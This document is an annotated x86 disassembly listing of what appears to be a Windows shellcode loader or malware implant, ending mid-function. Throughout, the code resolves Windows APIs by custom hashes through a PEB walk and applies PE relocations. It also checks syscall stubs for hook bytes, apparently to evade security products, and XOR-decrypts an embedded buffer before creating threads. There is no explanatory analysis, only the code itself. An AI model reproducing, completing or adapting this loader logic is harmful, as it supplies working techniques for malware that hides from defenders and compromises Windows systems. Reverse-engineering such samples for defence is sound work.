    movzx edx, byte ptr [ebp]
.L1269:
    test dl, dl
.L126b:
    je .L13e8
.L1271:
    xor ecx, ecx
.L1273:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1277:
    nop
.L1278:
    add ecx, 1
.L127b:
    cmp byte ptr [ebp + ecx], 0
.L1280:
    jne short .L1278
.L1282:
    mov edi, dword ptr [esp + 4]
.L1286:
    mov dword ptr [esp], ecx
.L1289:
    lea ebx, [esp + 0x14]
.L128d:
    test edi, edi
.L128f:
    jle short .L12d6
.L1291:
    mov dword ptr [esp + 0xf4], ebp
.L1298:
    xor ecx, ecx
.L129a:
    mov ebp, dword ptr [esp + 4]
.L129e:
    lea ebx, [esp + 0x14]
.L12a2:
    mov byte ptr [esp + 8], dl
.L12a6:
    jmp short .L12b4
.L12a8:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L12af:
    nop
.L12b0:
    movzx eax, byte ptr [esi + ecx]
.L12b4:
    lea edx, [eax - 0x41]
.L12b7:
    lea edi, [eax + 0x20]
.L12ba:
    cmp dl, 0x1a
.L12bd:
    cmovb eax, edi
.L12c0:
    mov byte ptr [ebx + ecx], al
.L12c3:
    add ecx, 1
.L12c6:
    cmp ecx, ebp
.L12c8:
    jl short .L12b0
.L12ca:
    movzx edx, byte ptr [esp + 8]
.L12cf:
    mov ebp, dword ptr [esp + 0xf4]
.L12d6:
    mov esi, dword ptr [esp]
.L12d9:
    test esi, esi
.L12db:
    jle .L1400
.L12e1:
    lea ecx, [esp + 0x78]
.L12e5:
    mov dword ptr [esp + 8], ebx
.L12e9:
    xor eax, eax
.L12eb:
    mov ebx, dword ptr [esp]
.L12ee:
    mov edi, ecx
.L12f0:
    jmp short .L12fd
.L12f2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L12f8:
    movzx edx, byte ptr [ebp + eax]
.L12fd:
    lea ecx, [edx - 0x41]
.L1300:
    lea esi, [edx + 0x20]
.L1303:
    cmp cl, 0x1a
.L1306:
    cmovb edx, esi
.L1309:
    mov byte ptr [edi + eax], dl
.L130c:
    add eax, 1
.L130f:
    cmp eax, ebx
.L1311:
    jne short .L12f8
.L1313:
    mov ebx, dword ptr [esp + 8]
.L1317:
    mov ecx, edi
.L1319:
    mov eax, dword ptr [esp + 4]
.L131d:
    mov esi, ecx
.L131f:
    mov byte ptr [esp + eax + 0x14], 0
.L1324:
    mov eax, dword ptr [esp]
.L1327:
    mov byte ptr [esp + eax + 0x78], 0
.L132c:
    xor eax, eax
.L132e:
    jmp short .L133b
.L1330:
    add eax, 1
.L1333:
    cmp dl, cl
.L1335:
    jne .L13d0
.L133b:
    movzx edx, byte ptr [ebx + eax]
.L133f:
    movzx ecx, byte ptr [esi + eax]
.L1343:
    test dl, dl
.L1345:
    jne short .L1330
.L1347:
    mov eax, esi
.L1349:
    mov esi, ecx
.L134b:
    mov ecx, eax
.L134d:
    mov eax, esi
.L134f:
    movzx edx, al
.L1352:
    neg edx
.L1354:
    mov eax, 1
.L1359:
    test edx, edx
.L135b:
    je short .L13b5
.L135d:
    movzx ebp, byte ptr [esp + 0x78]
.L1362:
    mov edx, ebp
.L1364:
    test dl, dl
.L1366:
    je short .L13b5
.L1368:
    movzx edi, byte ptr [esp + 0x14]
.L136d:
    mov edx, edi
.L136f:
    test dl, dl
.L1371:
    je short .L13b5
.L1373:
    mov esi, ebx
.L1375:
    mov eax, edi
.L1377:
    mov ebx, ebp
.L1379:
    mov ebp, esi
.L137b:
    jmp short .L138f
.L137d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1380:
    movzx eax, byte ptr [esi + 1]
.L1384:
    add esi, 1
.L1387:
    test al, al
.L1389:
    je .L1440
.L138f:
    cmp bl, al
.L1391:
    jne short .L1380
.L1393:
    mov edx, ebx
.L1395:
    xor eax, eax
.L1397:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L139e:
    .byte 0x66,0x90   /* nop */
.L13a0:
    cmp byte ptr [esi + eax], dl
.L13a3:
    jne short .L1380
.L13a5:
    add eax, 1
.L13a8:
    movzx edx, byte ptr [ecx + eax]
.L13ac:
    test dl, dl
.L13ae:
    jne short .L13a0
.L13b0:
    mov eax, 1
.L13b5:
    add esp, 0xdc
.L13bb:
    pop ebx
.L13bc:
    pop esi
.L13bd:
    pop edi
.L13be:
    pop ebp
.L13bf:
    ret
.L13c0:
    add esp, 0xdc
.L13c6:
    xor eax, eax
.L13c8:
    pop ebx
.L13c9:
    pop esi
.L13ca:
    pop edi
.L13cb:
    pop ebp
.L13cc:
    ret
.L13cd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L13d0:
    mov eax, esi
.L13d2:
    mov esi, ecx
.L13d4:
    mov ecx, eax
.L13d6:
    mov eax, esi
.L13d8:
    movzx esi, al
.L13db:
    sub edx, esi
.L13dd:
    jmp .L1354
.L13e2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L13e8:
    mov ecx, dword ptr [esp + 4]
.L13ec:
    mov dword ptr [esp], 0
.L13f3:
    test ecx, ecx
.L13f5:
    jg .L1291
.L13fb:
    lea ebx, [esp + 0x14]
.L13ff:
    nop
.L1400:
    lea ecx, [esp + 0x78]
.L1404:
    jmp .L1319
.L1409:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1410:
    movzx edx, byte ptr [ebp]
.L1414:
    mov dword ptr [esp + 4], 0
.L141c:
    test dl, dl
.L141e:
    jne .L1271
.L1424:
    mov dword ptr [esp], 0
.L142b:
    lea ebx, [esp + 0x14]
.L142f:
    lea ecx, [esp + 0x78]
.L1433:
    jmp .L1319
.L1438:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L143f:
    nop
.L1440:
    mov eax, ebp
.L1442:
    mov ebp, ebx
.L1444:
    mov ebx, eax
.L1446:
    mov eax, ebp
.L1448:
    jmp short .L145f
.L144a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1450:
    movzx eax, byte ptr [ecx + 1]
.L1454:
    add ecx, 1
.L1457:
    test al, al
.L1459:
    je .L13c0
.L145f:
    mov edx, edi
.L1461:
    cmp dl, al
.L1463:
    jne short .L1450
.L1465:
    xor eax, eax
.L1467:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L146e:
    .byte 0x66,0x90   /* nop */
.L1470:
    cmp byte ptr [ecx + eax], dl
.L1473:
    jne short .L1450
.L1475:
    add eax, 1
.L1478:
    movzx edx, byte ptr [ebx + eax]
.L147c:
    test dl, dl
.L147e:
    jne short .L1470
.L1480:
    jmp .L13b0
.L1485:
    nop
.L1486:
    nop
.L1487:
    nop
.L1488:
    nop
.L1489:
    nop
.L148a:
    nop
.L148b:
    nop
.L148c:
    nop
.L148d:
    nop
.L148e:
    nop
.L148f:
    nop
.L1490:
    push ebp
.L1491:
    push edi
.L1492:
    push esi
.L1493:
    push ebx
.L1494:
    mov eax, dword ptr [esp + 0x14]
.L1498:
    mov edx, dword ptr [eax + 0xa4]
.L149e:
    test edx, edx
.L14a0:
    je short .L1510
.L14a2:
    mov edi, dword ptr [esp + 0x18]
.L14a6:
    mov esi, dword ptr [eax + 0xa0]
.L14ac:
    mov ebx, dword ptr [edi]
.L14ae:
    add esi, ebx
.L14b0:
    mov edx, dword ptr [esi + 4]
.L14b3:
    mov edi, esi
.L14b5:
    test edx, edx
.L14b7:
    je short .L1510
.L14b9:
    mov ebp, ebx
.L14bb:
    sub ebp, dword ptr [eax + 0x34]
.L14be:
    .byte 0x66,0x90   /* nop */
.L14c0:
    sub edx, 8
.L14c3:
    lea eax, [esi + 8]
.L14c6:
    add ebx, dword ptr [edi]
.L14c8:
    mov ecx, edx
.L14ca:
    and ecx, 0xfffffffe
.L14cd:
    add ecx, eax
.L14cf:
    shr edx, 1
.L14d1:
    je short .L14f7
.L14d3:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L14d7:
    nop
.L14d8:
    movzx edx, byte ptr [eax + 1]
.L14dc:
    and edx, 0xfffffff0
.L14df:
    cmp dl, 0x30
.L14e2:
    jne short .L14f0
.L14e4:
    movzx edx, word ptr [eax]
.L14e7:
    and edx, 0xfff
.L14ed:
    add dword ptr [edx + ebx], ebp
.L14f0:
    add eax, 2
.L14f3:
    cmp eax, ecx
.L14f5:
    jne short .L14d8
.L14f7:
    add esi, dword ptr [edi + 4]
.L14fa:
    mov edx, dword ptr [esi + 4]
.L14fd:
    mov edi, esi
.L14ff:
    test edx, edx
.L1501:
    je short .L1510
.L1503:
    mov eax, dword ptr [esp + 0x18]
.L1507:
    mov ebx, dword ptr [eax]
.L1509:
    jmp short .L14c0
.L150b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L150f:
    nop
.L1510:
    pop ebx
.L1511:
    pop esi
.L1512:
    pop edi
.L1513:
    pop ebp
.L1514:
    ret
.L1515:
    nop
.L1516:
    nop
.L1517:
    nop
.L1518:
    nop
.L1519:
    nop
.L151a:
    nop
.L151b:
    nop
.L151c:
    nop
.L151d:
    nop
.L151e:
    nop
.L151f:
    nop
.L1520:
    push ebx
.L1521:
    mov eax, dword ptr [esp + 8]
.L1525:
    mov ecx, dword ptr [esp + 0xc]
.L1529:
    cmp byte ptr [eax - 1], 0xcc
.L152d:
    je short .L156d
.L152f:
    mov edx, dword ptr [esp + 0x10]
.L1533:
    test edx, edx
.L1535:
    je short .L1550
.L1537:
    cmp byte ptr [eax + 3], 0xe9
.L153b:
    movzx ebx, byte ptr [eax]
.L153e:
    je short .L1545
.L1540:
    cmp bl, 0xe9
.L1543:
    jne short .L1578
.L1545:
    add ecx, 1
.L1548:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L154f:
    nop
.L1550:
    mov edx, eax
.L1552:
    sub eax, 0x20
.L1555:
    cmp byte ptr [eax + 3], 0xe9
.L1559:
    movzx ebx, byte ptr [edx - 0x20]
.L155d:
    je short .L1564
.L155f:
    cmp bl, 0xe9
.L1562:
    jne short .L1578
.L1564:
    add ecx, 1
.L1567:
    cmp byte ptr [edx - 0x21], 0xcc
.L156b:
    jne short .L1550
.L156d:
    xor edx, edx
.L156f:
    mov eax, edx
.L1571:
    pop ebx
.L1572:
    ret
.L1573:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1577:
    nop
.L1578:
    xor edx, edx
.L157a:
    cmp bl, 0xb8
.L157d:
    jne short .L156f
.L157f:
    cmp byte ptr [eax + 5], 0xe8
.L1583:
    jne short .L156f
.L1585:
    cmp byte ptr [eax + 6], 3
.L1589:
    jne short .L156f
.L158b:
    cmp byte ptr [eax + 0xd], 0x8b
.L158f:
    jne short .L156f
.L1591:
    cmp byte ptr [eax + 0xe], 0xd4
.L1595:
    jne short .L156f
.L1597:
    movzx edx, byte ptr [eax + 2]
.L159b:
    mov ebx, edx
.L159d:
    movzx edx, byte ptr [eax + 1]
.L15a1:
    shl ebx, 8
.L15a4:
    or edx, ebx
.L15a6:
    add edx, ecx
.L15a8:
    jmp short .L156f
.L15aa:
    nop
.L15ab:
    nop
.L15ac:
    nop
.L15ad:
    nop
.L15ae:
    nop
.L15af:
    nop
/* custom 32-bit API-name hash (case-sensitive export name) */
.L15b0:
    push ebx
.L15b1:
    mov ebx, dword ptr [esp + 8]
.L15b5:
    movsx edx, byte ptr [ebx]
.L15b8:
    test dl, dl
.L15ba:
    je short .L1600
.L15bc:
    mov ecx, 0x10
.L15c1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L15c8:
    lea eax, [edx + ecx]
.L15cb:
    add ebx, 1
.L15ce:
    mov edx, eax
.L15d0:
    shr edx, 8
.L15d3:
    add eax, edx
.L15d5:
    movsx edx, byte ptr [ebx]
.L15d8:
    mov ecx, eax
.L15da:
    shl ecx, 7
.L15dd:
    xor ecx, eax
.L15df:
    test dl, dl
.L15e1:
    jne short .L15c8
.L15e3:
    mov eax, ecx
.L15e5:
    pop ebx
.L15e6:
    xor eax, 9
.L15e9:
    add ecx, eax
.L15eb:
    mov eax, ecx
.L15ed:
    shl eax, 0xd
.L15f0:
    xor eax, ecx
.L15f2:
    mov ecx, eax
.L15f4:
    shr ecx, 0x13
.L15f7:
    add eax, ecx
.L15f9:
    ret
.L15fa:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1600:
    mov eax, 0x52029
.L1605:
    pop ebx
.L1606:
    ret
.L1607:
    nop
.L1608:
    nop
.L1609:
    nop
.L160a:
    nop
.L160b:
    nop
.L160c:
    nop
.L160d:
    nop
.L160e:
    nop
.L160f:
    nop
.L1610:
    push edi
.L1611:
    push esi
.L1612:
    push ebx
.L1613:
    sub esp, 0x10
.L1616:
    mov ebx, dword ptr [esp + 0x24]
.L161a:
    mov esi, dword ptr [esp + 0x20]
.L161e:
    test ebx, ebx
.L1620:
    je short .L1680
.L1622:
    call .L1190
.L1627:
    mov dword ptr [esp + 4], 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L162f:
    mov dword ptr [esp + 8], eax
.L1633:
    mov dword ptr [esp], 0
.L163a:
    call .Lfa0
.L163f:
    lea ecx, [ebx + 1]
.L1642:
    mov edx, dword ptr fs:[0x18]
.L1649:
    mov dword ptr [esp + 8], ecx
.L164d:
    mov dword ptr [esp + 4], 8
.L1655:
    mov edx, dword ptr [edx + 0x30]
.L1658:
    mov edx, dword ptr [edx + 0x18]
.L165b:
    mov dword ptr [esp], edx
.L165e:
    call eax
.L1660:
    sub esp, 0xc
.L1663:
    test esi, esi
.L1665:
    je short .L1675
.L1667:
    test eax, eax
.L1669:
    je short .L1680
.L166b:
    add ebx, esi
.L166d:
    mov edi, eax
.L166f:
    nop
.L1670:
    movsb
.L1671:
    cmp ebx, esi
.L1673:
    jne short .L1670
.L1675:
    add esp, 0x10
.L1678:
    pop ebx
.L1679:
    pop esi
.L167a:
    pop edi
.L167b:
    ret
.L167c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1680:
    add esp, 0x10
.L1683:
    xor eax, eax
.L1685:
    pop ebx
.L1686:
    pop esi
.L1687:
    pop edi
.L1688:
    ret
.L1689:
    nop
.L168a:
    nop
.L168b:
    nop
.L168c:
    nop
.L168d:
    nop
.L168e:
    nop
.L168f:
    nop
.L1690:
    push esi
.L1691:
    push ebx
.L1692:
    mov ebx, dword ptr [esp + 0xc]
.L1696:
    test ebx, ebx
.L1698:
    je short .L16f0
.L169a:
    mov eax, ebx
.L169c:
    call .L2500
.L16a1:
    lea esi, [eax + eax]
.L16a4:
    add esi, ebx
.L16a6:
    mov ecx, 0x10
.L16ab:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L16af:
    nop
.L16b0:
    movzx eax, byte ptr [ebx]
.L16b3:
    cmp al, 0x60
.L16b5:
    lea edx, [eax - 0x20]
.L16b8:
    cmova eax, edx
.L16bb:
    add ebx, 1
.L16be:
    movzx edx, al
.L16c1:
    lea eax, [edx + ecx]
.L16c4:
    mov edx, eax
.L16c6:
    shr edx, 8
.L16c9:
    add eax, edx
.L16cb:
    mov ecx, eax
.L16cd:
    shl ecx, 7
.L16d0:
    xor ecx, eax
.L16d2:
    cmp ebx, esi
.L16d4:
    jne short .L16b0
.L16d6:
    mov eax, ecx
.L16d8:
    pop ebx
.L16d9:
    pop esi
.L16da:
    xor eax, 9
.L16dd:
    add eax, ecx
.L16df:
    mov ecx, eax
.L16e1:
    shl ecx, 0xd
.L16e4:
    xor eax, ecx
.L16e6:
    mov ecx, eax
.L16e8:
    shr ecx, 0x13
.L16eb:
    add eax, ecx
.L16ed:
    ret
.L16ee:
    .byte 0x66,0x90   /* nop */
.L16f0:
    xor esi, esi
.L16f2:
    jmp short .L16a4
.L16f4:
    nop
.L16f5:
    nop
.L16f6:
    nop
.L16f7:
    nop
.L16f8:
    nop
.L16f9:
    nop
.L16fa:
    nop
.L16fb:
    nop
.L16fc:
    nop
.L16fd:
    nop
.L16fe:
    nop
.L16ff:
    nop
.L1700:
    push ebp
.L1701:
    xor eax, eax
.L1703:
    mov ecx, 0x4c
.L1708:
    push edi
.L1709:
    push esi
.L170a:
    push ebx
.L170b:
    sub esp, 0x32c
.L1711:
    lea ebx, [esp + 0x60]
.L1715:
    mov edi, ebx
.L1717:
    rep stosd
.L1719:
    mov eax, dword ptr [esp + 0x340]
.L1720:
    mov dword ptr [esp + 0x174], eax
.L1727:
    mov eax, dword ptr [esp + 0x344]
.L172e:
    mov dword ptr [esp + 0x178], eax
.L1735:
    mov eax, dword ptr [esp + 0x348]
.L173c:
    mov dword ptr [esp + 0x17c], eax
.L1743:
    mov eax, dword ptr [esp + 0x34c]
.L174a:
    mov dword ptr [esp + 0x180], eax
.L1751:
    call .L91
.L1756:
    mov dword ptr [esp + 0x170], eax
.L175d:
    mov edx, dword ptr fs:[0x30]
.L1764:
    movzx eax, byte ptr [edx + 0x68]
.L1768:
    and eax, 0x70
.L176b:
    cmp al, 0x70
.L176d:
    je .L1cac
.L1773:
    mov eax, dword ptr [edx + 0xc]
.L1776:
    jmp short .L1783
.L1778:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L177f:
    nop
.L1780:
    sub eax, 1
.L1783:
    cmp word ptr [eax], 0x5a4d   /* literal "MZ" */
.L1788:
    jne short .L1780
.L178a:
    mov edx, dword ptr [eax + 0x3c]
.L178d:
    lea ecx, [edx - 0x40]
.L1790:
    cmp ecx, 0x3bf
.L1796:
    ja short .L1780
.L1798:
    cmp dword ptr [eax + edx], 0x4550
.L179f:
    jne short .L1780
.L17a1:
    mov dword ptr [esp + 8], eax
.L17a5:
    mov dword ptr [esp + 4], 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L17ad:
    mov dword ptr [esp], ebx
.L17b0:
    mov dword ptr [esp + 0x60], eax
.L17b4:
    call .Lfa0
.L17b9:
    mov dword ptr [esp + 8], 1
.L17c1:
    mov dword ptr [esp + 4], 0
.L17c9:
    mov dword ptr [esp], eax
.L17cc:
    mov dword ptr [esp + 0xf8], eax
.L17d3:
    call .L1520
.L17d8:
    mov word ptr [esp + 0xfc], ax
.L17e0:
    mov eax, dword ptr [esp + 0xf8]
.L17e7:
    mov dword ptr [esp], eax
.L17ea:
    call .L11d0
.L17ef:
    mov dword ptr [esp + 4], 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L17f7:
    mov dword ptr [esp + 0x100], eax
.L17fe:
    mov eax, dword ptr [esp + 0x60]
.L1802:
    mov dword ptr [esp], ebx
.L1805:
    mov dword ptr [esp + 8], eax
.L1809:
    call .Lfa0
.L180e:
    mov dword ptr [esp + 8], 1
.L1816:
    mov dword ptr [esp + 4], 0
.L181e:
    mov dword ptr [esp], eax
.L1821:
    mov dword ptr [esp + 0x110], eax
.L1828:
    call .L1520
.L182d:
    mov word ptr [esp + 0x114], ax
.L1835:
    mov eax, dword ptr [esp + 0x110]
.L183c:
    mov dword ptr [esp], eax
.L183f:
    call .L11d0
.L1844:
    mov dword ptr [esp + 4], 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L184c:
    mov dword ptr [esp + 0x118], eax
.L1853:
    mov eax, dword ptr [esp + 0x60]
.L1857:
    mov dword ptr [esp], ebx
.L185a:
    mov dword ptr [esp + 8], eax
.L185e:
    call .Lfa0
.L1863:
    mov dword ptr [esp + 4], 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L186b:
    mov dword ptr [esp + 0xc4], eax
.L1872:
    mov eax, dword ptr [esp + 0x60]
.L1876:
    mov dword ptr [esp], ebx
.L1879:
    mov dword ptr [esp + 8], eax
.L187d:
    call .Lfa0
.L1882:
    mov dword ptr [esp + 4], 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L188a:
    mov dword ptr [esp + 0xd0], eax
.L1891:
    mov eax, dword ptr [esp + 0x60]
.L1895:
    mov dword ptr [esp], ebx
.L1898:
    mov dword ptr [esp + 8], eax
.L189c:
    call .Lfa0
.L18a1:
    mov dword ptr [esp + 4], 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L18a9:
    mov dword ptr [esp + 0xcc], eax
.L18b0:
    mov eax, dword ptr [esp + 0x60]
.L18b4:
    mov dword ptr [esp], ebx
.L18b7:
    mov dword ptr [esp + 8], eax
.L18bb:
    call .Lfa0
.L18c0:
    mov dword ptr [esp + 8], 1
.L18c8:
    mov dword ptr [esp + 4], 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L18d0:
    mov dword ptr [esp], 0
.L18d7:
    mov dword ptr [esp + 0xc0], eax
.L18de:
    mov dword ptr [esp + 0x50], 0
.L18e6:
    mov dword ptr [esp + 0x54], 0
.L18ee:
    call .L10b0
.L18f3:
    mov dword ptr [esp], eax
.L18f6:
    mov dword ptr [esp + 0x54], eax
.L18fa:
    call .L24e0
.L18ff:
    mov dword ptr [esp + 8], 0
.L1907:
    add eax, eax
.L1909:
    mov dword ptr [esp + 4], 0
.L1911:
    mov word ptr [esp + 0x50], ax
.L1916:
    add eax, 2
.L1919:
    mov word ptr [esp + 0x52], ax
.L191e:
    lea eax, [esp + 0x64]
.L1922:
    mov dword ptr [esp + 0x10], eax
.L1926:
    lea eax, [esp + 0x50]
.L192a:
    mov dword ptr [esp + 0xc], eax
.L192e:
    mov dword ptr [esp], 1
.L1935:
    call dword ptr [esp + 0xd0]
.L193c:
    sub esp, 0x14
.L193f:
    mov dword ptr [esp + 8], 1
.L1947:
    mov dword ptr [esp + 4], 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L194f:
    mov dword ptr [esp], 0
.L1956:
    mov dword ptr [esp + 0x58], 0
.L195e:
    mov dword ptr [esp + 0x5c], 0
.L1966:
    call .L10b0
.L196b:
    mov dword ptr [esp], eax
.L196e:
    mov dword ptr [esp + 0x5c], eax
.L1972:
    call .L24e0
.L1977:
    mov dword ptr [esp + 8], 0
.L197f:
    add eax, eax
.L1981:
    mov dword ptr [esp + 4], 0
.L1989:
    mov word ptr [esp + 0x58], ax
.L198e:
    add eax, 2
.L1991:
    mov word ptr [esp + 0x5a], ax
.L1996:
    lea eax, [esp + 0x68]
.L199a:
    mov dword ptr [esp + 0x10], eax
.L199e:
    lea eax, [esp + 0x58]
.L19a2:
    mov dword ptr [esp + 0xc], eax
.L19a6:
    mov dword ptr [esp], 1
.L19ad:
    call dword ptr [esp + 0xd0]
.L19b4:
    sub esp, 0x14
.L19b7:
    mov eax, dword ptr [esp + 0x64]
/* wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) */
.L19bb:
    mov dword ptr [esp + 4], 0x7bd7a4ab   /* API hash 0x7bd7a4ab -> WaitForSingleObject */
.L19c3:
    mov dword ptr [esp], ebx
.L19c6:
    mov dword ptr [esp + 8], eax
.L19ca:
    call .Lfa0
.L19cf:
    mov dword ptr [esp + 4], 0x7c671   /* API hash 0x0007c671 -> CreateThread */
.L19d7:
    mov dword ptr [esp + 0xb4], eax
.L19de:
    mov eax, dword ptr [esp + 0x64]
.L19e2:
    mov dword ptr [esp], ebx
.L19e5:
    mov dword ptr [esp + 8], eax
.L19e9:
    call .Lfa0
.L19ee:
    mov dword ptr [esp], ebx
.L19f1:
    mov dword ptr [esp + 0x9c], eax
.L19f8:
    mov eax, dword ptr [esp + 0x350]
.L19ff:
    mov dword ptr [esp + 4], eax
.L1a03:
    call .L2550
.L1a08:
    mov edx, dword ptr [eax]
.L1a0a:
    mov esi, eax
.L1a0c:
    mov eax, dword ptr [eax + 4]
.L1a0f:
    mov edi, eax
.L1a11:
    or edi, edx
.L1a13:
    jne .L1de0
.L1a19:
    mov eax, dword ptr [esi + 8]
.L1a1c:
    test eax, eax
.L1a1e:
    jne .L1cb7
.L1a24:
    mov eax, dword ptr [esp + 0x15c]
.L1a2b:
    test eax, eax
.L1a2d:
    je .L1df5
.L1a33:
    mov dword ptr [esp], eax
.L1a36:
    call .L2450
.L1a3b:
    mov edx, dword ptr [esp + 0x15c]
.L1a42:
    mov dword ptr [esp + 0x2c], eax
.L1a46:
    mov dword ptr [esp + 0x30], edx
.L1a4a:
    mov edi, dword ptr [esp + 0x168]
.L1a51:
    mov eax, edi
.L1a53:
    mov dword ptr [esp + 0x190], edi
.L1a5a:
    mov byte ptr [esp + 0x37], al
.L1a5e:
    mov eax, dword ptr [esp + 0x188]
.L1a65:
    test eax, eax
.L1a67:
    je short .L1abe
.L1a69:
    test edx, edx
.L1a6b:
    je .L1e6d
.L1a71:
    mov edi, dword ptr [esp + 0x2c]
.L1a75:
    mov edx, dword ptr [esp + 0x18c]
.L1a7c:
    mov dword ptr [esp + 0x10], edi
.L1a80:
    mov edi, dword ptr [esp + 0x30]
.L1a84:
    mov dword ptr [esp + 4], edx
.L1a88:
    mov dword ptr [esp], edx
.L1a8b:
    mov dword ptr [esp + 8], eax
.L1a8f:
    mov dword ptr [esp + 0xc], edi
.L1a93:
    call .Lc0
.L1a98:
    mov eax, dword ptr [esp + 0x68]
.L1a9c:
    mov dword ptr [esp + 4], 0xc5185ab8   /* 0xc5185ab8: unresolved API hash (used with export resolver) */
.L1aa4:
    mov dword ptr [esp], ebx
.L1aa7:
    mov dword ptr [esp + 8], eax
.L1aab:
    call .Lfa0
.L1ab0:
    mov edx, dword ptr [esp + 0x15c]
.L1ab7:
    mov dword ptr [esp + 0xbc], eax
.L1abe:
    test edx, edx
.L1ac0:
    je short .L1afa
.L1ac2:
    mov ebp, dword ptr [esp + 0x2c]
.L1ac6:
    test ebp, ebp
.L1ac8:
    jle short .L1afa
.L1aca:
    mov eax, dword ptr [esp + 0x30]
.L1ace:
    movzx ecx, byte ptr [esp + 0x37]
.L1ad3:
    xor edi, edi
.L1ad5:
    mov edx, eax
.L1ad7:
    add ebp, eax
.L1ad9:
    xor eax, eax
.L1adb:
    jmp short .L1ae8
.L1add:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1ae0:
    movzx ecx, byte ptr [esp + eax + 0x190]
.L1ae8:
    add eax, 1
.L1aeb:
    xor byte ptr [edx], cl
.L1aed:
    cmp eax, 4
.L1af0:
    cmove eax, edi
.L1af3:
    add edx, 1
.L1af6:
    cmp ebp, edx
.L1af8:
    jne short .L1ae0
.L1afa:
    mov edi, dword ptr [esp + 0x2c]
.L1afe:
    mov eax, dword ptr [esp + 0x17c]
.L1b05:
    mov edx, dword ptr [esp + 0x180]
.L1b0c:
    mov dword ptr [esp + 0x10], edi
.L1b10:
    mov edi, dword ptr [esp + 0x30]
.L1b14:
    mov dword ptr [esp + 8], edx
.L1b18:
    mov dword ptr [esp + 4], eax
.L1b1c:
    mov dword ptr [esp], eax
.L1b1f:
    mov dword ptr [esp + 0xc], edi
.L1b23:
    call .Lc0
.L1b28:
    mov ecx, dword ptr [esp + 0x15c]
.L1b2f:
    mov eax, dword ptr [esp + 0x180]
.L1b36:
    mov edx, dword ptr [esp + 0x17c]
.L1b3d:
    test ecx, ecx
.L1b3f:
    je .L1e64
.L1b45:
    lea eax, [edx + eax - 8]
.L1b49:
    mov dword ptr [esp + 4], esi
.L1b4d:
    mov dword ptr [esp], ebx
.L1b50:
    mov dword ptr [esp + 0x184], eax
.L1b57:
    call .L5a0
.L1b5c:
    mov edx, dword ptr [esi + 0x20]
.L1b5f:
    mov eax, dword ptr fs:[0x18]
.L1b65:
    mov dword ptr [esp + 8], edx
.L1b69:
    mov dword ptr [esp + 4], 0
.L1b71:
    mov eax, dword ptr [eax + 0x30]
.L1b74:
    mov eax, dword ptr [eax + 0x18]
.L1b77:
    mov dword ptr [esp], eax
.L1b7a:
    call dword ptr [esp + 0xc4]
.L1b81:
    mov edx, dword ptr [esi + 0x10]
.L1b84:
    sub esp, 0xc
.L1b87:
    mov eax, dword ptr fs:[0x18]
.L1b8d:
    mov dword ptr [esp + 8], edx
.L1b91:
    mov dword ptr [esp + 4], 0
.L1b99:
    mov eax, dword ptr [eax + 0x30]
.L1b9c:
    mov eax, dword ptr [eax + 0x18]
.L1b9f:
    mov dword ptr [esp], eax
.L1ba2:
    call dword ptr [esp + 0xc4]
.L1ba9:
    mov edx, dword ptr [esi + 0x30]
.L1bac:
    sub esp, 0xc
.L1baf:
    mov eax, dword ptr fs:[0x18]
.L1bb5:
    mov dword ptr [esp + 8], edx
.L1bb9:
    mov dword ptr [esp + 4], 0
.L1bc1:
    mov eax, dword ptr [eax + 0x30]
.L1bc4:
    mov eax, dword ptr [eax + 0x18]
.L1bc7:
    mov dword ptr [esp], eax
.L1bca:
    call dword ptr [esp + 0xc4]
.L1bd1:
    mov edx, dword ptr [esi + 0x28]
.L1bd4:
    sub esp, 0xc
.L1bd7:
    mov eax, dword ptr fs:[0x18]
.L1bdd:
    mov dword ptr [esp + 8], edx
.L1be1:
    mov dword ptr [esp + 4], 0
.L1be9:
    mov eax, dword ptr [eax + 0x30]
.L1bec:
    mov eax, dword ptr [eax + 0x18]
.L1bef:
    mov dword ptr [esp], eax
.L1bf2:
    call dword ptr [esp + 0xc4]
.L1bf9:
    sub esp, 0xc
.L1bfc:
    mov eax, dword ptr fs:[0x18]
.L1c02:
    mov dword ptr [esp + 8], esi
.L1c06:
    mov dword ptr [esp + 4], 0
